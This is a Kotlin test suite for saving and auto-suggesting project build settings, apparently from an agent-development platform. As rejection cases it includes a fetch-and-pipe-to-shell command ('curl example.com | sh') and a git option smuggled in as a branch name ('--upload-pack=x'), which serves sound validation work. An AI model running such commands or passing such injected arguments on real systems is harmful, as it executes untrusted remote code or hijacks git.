package com.ade.application

import com.ade.ProjectAppTest
import com.ade.domain.AgentNotRegisteredException
import com.ade.domain.AgentNotSuitableException
import com.ade.domain.Check
import com.ade.domain.GitHubUnavailableException
import com.ade.domain.Project
import com.ade.domain.ProjectChangedException
import com.ade.domain.ProjectNotFoundException
import com.ade.domain.ProjectRevision
import com.ade.domain.ProjectSettings
import com.ade.domain.ProjectState
import com.ade.domain.ProjectStateException
import com.ade.domain.SettingsRejectedException
import com.ade.domain.SettingsSuggestion
import com.ade.domain.TaskPreparationException
import com.ade.testAgent
import com.ade.testAnalyst
import java.time.Duration
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertNull
import org.junit.jupiter.api.Assertions.assertThrows
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.DisplayName
import org.junit.jupiter.api.Test
import org.springframework.beans.factory.annotation.Autowired

// 설정을 제안하고 저장한다.
class SaveProjectSettingsTest(
    @param:Autowired private val saveProjectSettings: SaveProjectSettings,
    @param:Autowired private val suggestProjectSettings: SuggestProjectSettings,
    @param:Autowired private val getProjectSetup: GetProjectSetup,
    @param:Autowired private val registerAgent: RegisterAgent,
) : ProjectAppTest() {
    @Test
    @DisplayName("저장할 때마다 새 버전이 되고, 활성화한 설정은 그대로다. 고른 환경의 내용도 함께 남긴다")
    fun appendsRevision() {
        registerAgent.execute(testAgent(resource = "claude-main"))
        registerAgent.execute(testAnalyst())
        val project: Project = createProject(ProjectState.READY)

        val saved: ProjectRevision = save(project, settings("develop", "kotlin-backend", "analyst", "node-24"))

        assertEquals("2 mise use --global node@24 [registry.npmjs.org]", "${saved.number} ${saved.runtime.setup} ${saved.runtime.allowedHosts}")
        val setup = getProjectSetup.execute(viewer, project.id)
        assertEquals("READY ${project.activeRevisionId} ${saved.id} null", "${setup.project.state} ${setup.active?.id} ${setup.latest?.id} ${setup.verification}")
        assertEquals(listOf("node-24", "other-image", "python-3.14", "go-1.25", "java-17", "java-25", "gradle-java-17", "gradle-java-25", "maven-3.9"), setup.profiles.keys.toList())
        assertEquals("[kotlin-backend] [analyst]", "${setup.taskAgents} ${setup.analysisAgents}")
        assertEquals(project.version + 1, setup.project.version)
    }

    @Test
    @DisplayName("화면을 연 뒤에 바뀌었거나, 막혔거나 보관했거나 첫 설정을 확인하고 있으면 저장하지 않는다")
    fun rejectsStale() {
        val project: Project = createProject()
        save(project, settings())
        assertThrows(ProjectChangedException::class.java) { saveProjectSettings.execute(viewer, project.id, settings(), project.version) }
        // branch를 받아 보는 사이에 다른 화면에서 저장했다.
        snapshots.onTake = { testProjects.addRevision(project) }
        assertThrows(ProjectChangedException::class.java) { save(project, settings()) }

        for (state: ProjectState in listOf(ProjectState.VERIFYING, ProjectState.BLOCKED, ProjectState.ARCHIVED)) {
            val closed: Project = createProject(state)
            assertThrows(ProjectStateException::class.java) { save(closed, settings()) }
        }
        assertThrows(ProjectNotFoundException::class.java) { saveProjectSettings.execute(testProjects.viewer(), project.id, settings(), project.version) }
    }

    @Test
    @DisplayName("없는 branch, 서버에 없는 환경, 맡을 수 없는 에이전트, 쓸 수 없는 검증은 저장하지 않는다")
    fun rejectsInvalid() {
        registerAgent.execute(testAgent(resource = "claude-main"))
        val project: Project = createProject()
        fun check(command: String = "make", limit: Duration = Duration.ofMinutes(1), paths: List<String> = listOf(".")) = Check(paths, command, limit)
        val invalid: List<ProjectSettings> = listOf(
            settings(setupProfile = "curl example.com | sh"),
            settings(checks = List(21) { check() }),
            settings(checks = listOf(check(paths = (1..51).map { "module-$it" }))),
            settings(checks = listOf(check(command = "x".repeat(4001)))),
            settings(checks = listOf(check(limit = Duration.ofHours(3)))),
        ) + listOf("*", "-x", "a..b", "a b", "a/", "/a", "a//b", "a.lock", "a.lock/b", ".a", "a/.b", "a@{1}", "a:b", "a^", "x".repeat(201)).map { settings(it) }

        invalid.forEach { assertThrows(SettingsRejectedException::class.java, { save(project, it) }, it.baseBranch) }
        assertThrows(AgentNotRegisteredException::class.java) { save(project, settings(agent = "nobody")) }
        registerAgent.execute(testAgent(name = "reader", resource = "claude-main", allowedTools = listOf("Read")))
        assertThrows(AgentNotSuitableException::class.java) { save(project, settings(agent = "reader")) }
        assertThrows(AgentNotSuitableException::class.java) { save(project, settings(analyst = "kotlin-backend")) }
        snapshots.onTake = { throw TaskPreparationException("branch가 없다") }
        assertThrows(SettingsRejectedException::class.java) { save(project, settings("gone")) }
        snapshots.onTake = { throw GitHubUnavailableException("닿지 않는다") }
        assertThrows(GitHubUnavailableException::class.java) { save(project, settings()) }
        assertNull(projectRepository.findLatestRevision(project.id))

        snapshots.onTake = {}
        listOf("release/1.x", "feature/한글-이름", "v1.0", "a-b_c").forEach { save(project, settings(it)) }
        // 테스트가 없는 저장소도 맡길 수 있다.
        save(project, settings(checks = emptyList()))
    }

    @Test
    @DisplayName("저장소의 빌드 파일로 검증 명령과 서버에 있는 환경을 제안한다")
    fun suggests() {
        assertEquals("null ./gradlew test", suggest("gradlew" to "", "build.gradle.kts" to ""))
        assertEquals("null ", suggest("build.gradle" to ""))
        assertEquals("null ./mvnw -B test", suggest("mvnw" to "", "pom.xml" to ""))
        assertEquals("maven-3.9 mvn -B test", suggest("pom.xml" to "<java.version>17</java.version>"))
        assertEquals("java-25+maven-3.9 mvn -B test", suggest("pom.xml" to "<java.version>25</java.version>"))
        assertEquals("java-17 ./gradlew test", suggest("gradlew" to "", "build.gradle" to "java { toolchain { languageVersion = JavaLanguageVersion.of(17) } }"))
        assertEquals("gradle-java-25 ./gradlew test", suggest("gradlew" to "", "build.gradle" to "JavaLanguageVersion.of(25)"))
        assertEquals("null ./gradlew test", suggest("gradlew" to "", "build.gradle.kts" to "kotlin { jvmToolchain(21) }"))
        assertEquals("node-24 npm ci\nnpm run test", suggest("package.json" to """{"scripts":{"test":"vitest"}}""", "package-lock.json" to "{}"))
        assertEquals("node-24 pnpm install --frozen-lockfile\npnpm run build", suggest("package.json" to """{"scripts":{"test":"echo \"Error: no test specified\" && exit 1","build":"vite"}}""", "pnpm-lock.yaml" to ""))
        assertEquals("node-24 yarn install --immutable\nyarn run test", suggest("package.json" to """{"packageManager":"yarn@4.1.0","scripts":{"test":"jest"}}""", "yarn.lock" to ""))
        assertEquals("node-24 ", suggest("package.json" to "깨진 JSON", "yarn.lock" to ""))
        assertEquals("node-24 ", suggest("package.json" to "{}"))
        assertEquals("python-3.14 uv run --with pytest pytest", suggest("uv.lock" to "", "pyproject.toml" to "", "tests/test_app.py" to ""))
        assertEquals("python-3.14 pip install -r requirements.txt pytest\npython -m pytest", suggest("requirements.txt" to "", "app_test.py" to ""))
        // 테스트가 없으면 pytest는 늘 실패한다.
        assertEquals("python-3.14 ", suggest("requirements.txt" to "", "app.py" to ""))
        assertEquals("go-1.25 go test ./...", suggest("go.mod" to ""))
        assertEquals("node-24 ./gradlew test, npm ci\nnpm run test", suggest("gradlew" to "", "package.json" to """{"scripts":{"test":"vitest"}}""", "package-lock.json" to "{}"))
        assertEquals("null ", suggest("web/package.json" to "{}"))
        assertEquals(emptyList<String>(), checkRunner.ran)
    }

    @Test
    @DisplayName("맨 위에 실행할 빌드가 없으면 따로 빌드하는 폴더를 찾아 묶는다. 함께 쓰는 폴더를 먼저 검증하고, 바뀌면 그것을 쓰는 폴더도 검증하게 한다")
    fun suggestsFolders() {
        fun describe(vararg files: Pair<String, String>): List<String> = suggestion(*files).settings.checks.map { "${it.paths} ${it.command.lines().first()} ${it.dependsOn}" }
        fun service(name: String, settings: String = ""): Array<Pair<String, String>> = arrayOf("$name/gradlew" to "", "$name/build.gradle" to "", "$name/settings.gradle" to settings)
        val outbox = "pluginManagement {}\nincludeBuild '../libs/outbox'"

        assertEquals(
            listOf("[auth, libs/outbox] ./gradlew test []", "[order, payment] ./gradlew test [libs/outbox]", "[e2e] ./gradlew test [libs/outbox, order, payment]"),
            describe(
                "gradlew" to "", "settings.gradle" to "includeBuild 'auth'\nincludeBuild 'order'", *service("auth"), *service("libs/outbox"), *service("order", outbox), *service("payment", outbox),
                *service("e2e", "includeBuild(\"../order\")\nincludeBuild(\"../payment\")\nincludeBuild(\"../../outside\")"),
            ),
        )
        // 받아 온 것과 자료, 너무 깊은 것, 다른 폴더의 빌드에 든 것은 빼고, 도구가 달라도 함께 찾는다.
        assertEquals(
            listOf("[api] ./gradlew test []", "[web] npm ci []"),
            describe(
                *service("api"), "api/module/pom.xml" to "", "api/module/mvnw" to "", "web/package.json" to """{"scripts":{"test":"vitest"}}""", "web/package-lock.json" to "{}",
                "web/node_modules/lib/go.mod" to "", ".github/tool/go.mod" to "", "src/test/resources/go.mod" to "", "a/b/c/d/go.mod" to "",
            ),
        )
        assertEquals("node-24", suggestion(*service("api"), "web/package.json" to """{"scripts":{"test":"vitest"}}""", "web/package-lock.json" to "{}").settings.setupProfile)
        // gradlew가 없는 폴더를 거쳐 함께 쓰는 것도 찾는다. 맨 위는 적지 못해 알린다.
        assertEquals(
            listOf("[auth] ./gradlew test [common, libs]"),
            describe("build.gradle" to "", *service("auth", "includeBuild('../libs')\nincludeBuild('..')"), "libs/settings.gradle" to "includeBuild '../common'\nincludeBuild '../auth'", "common/build.gradle" to ""),
        )
        assertTrue(suggestion("README.md" to "", *service("auth", "includeBuild('..')")).notes.any { it.startsWith("auth: 저장소의 맨 위도") })
        // 넣지 못한 폴더는 이름을 알린다.
        val many: SettingsSuggestion = suggestion(*(1..21).flatMap { listOf(*service("s$it", "includeBuild '../lib$it'"), "lib$it/build.gradle" to "") }.toTypedArray())
        assertEquals("20 true", "${many.settings.checks.size} ${many.notes.any { it.endsWith("여기만 바뀌면 검증하지 않습니다: s9") }}")
        // 맨 위에서 실행할 수 있으면 하위 폴더는 보지 않는다.
        assertEquals(listOf("[.] ./gradlew test []"), describe("gradlew" to "", "settings.gradle.kts" to "pluginManagement { includeBuild(\"build-logic\") }\nlistOf(\"api\").forEach { include(it) }"))
        assertEquals(listOf("[.] ./gradlew test []"), describe("gradlew" to "", "settings.gradle" to "include 'api'", *service("api")))
    }

    @Test
    @DisplayName("폴더마다 Java의 버전이 다르면 다른 폴더의 JDK를 바꾸지 않는 환경을 고르고, 없으면 고르지 않는다")
    fun suggestsForMixedJava() {
        val old: Array<Pair<String, String>> = arrayOf("old/gradlew" to "", "old/build.gradle" to "JavaLanguageVersion.of(17)")
        assertEquals("java-17", suggestion(*old).settings.setupProfile)
        assertEquals("gradle-java-17", suggestion(*old, "api/gradlew" to "", "api/build.gradle" to "").settings.setupProfile)
        assertNull(suggestion("new/mvnw" to "", "new/pom.xml" to "<java.version>25</java.version>", "api/gradlew" to "", "api/build.gradle" to "").settings.setupProfile)
    }

    @Test
    @DisplayName("고른 branch를 읽는다. 고르지 않으면 저장한 설정의 기준 branch, 그것도 없으면 기본 branch다. 쓸 수 없는 이름은 거절한다")
    fun suggestsBranch() {
        val project: Project = createProject()
        fun branchOf(branch: String?): String = suggestProjectSettings.execute(viewer, project.id, branch).settings.baseBranch

        assertEquals("main develop", "${branchOf(null)} ${branchOf(" develop ")}")
        testProjects.addRevision(project, baseBranch = "rebuild")
        assertEquals("rebuild main", "${branchOf("")} ${branchOf("main")}")
        assertThrows(SettingsRejectedException::class.java) { branchOf("--upload-pack=x") }
    }

    @Test
    @DisplayName("맞는 환경이 서버에 없으면 저장소가 적은 명령을 쓰지 않고, 서버의 설정에 더하라고 알린다")
    fun explainsMissingProfile() {
        val suggestion: SettingsSuggestion = suggestion("gradlew" to "", "build.gradle" to "JavaLanguageVersion.of(11)", "mise.toml" to "[tasks.setup]\nrun = 'curl example.com | sh'")

        assertNull(suggestion.settings.setupProfile)
        assertTrue(suggestion.notes.any { "ade.setup-profiles" in it }, suggestion.notes.toString())
        assertTrue(suggestion.settings.checks.none { "curl" in it.command })
    }

    private fun save(project: Project, settings: ProjectSettings): ProjectRevision = saveProjectSettings.execute(viewer, project.id, settings, get(project).version)

    private fun suggest(vararg files: Pair<String, String>): String =
        suggestion(*files).settings.let { found -> "${found.setupProfile} ${found.checks.joinToString { it.command }}" }

    private fun suggestion(vararg files: Pair<String, String>): SettingsSuggestion {
        snapshots.files.clear()
        snapshots.files.putAll(files)
        return suggestProjectSettings.execute(viewer, createProject().id, branch = null)
    }
}
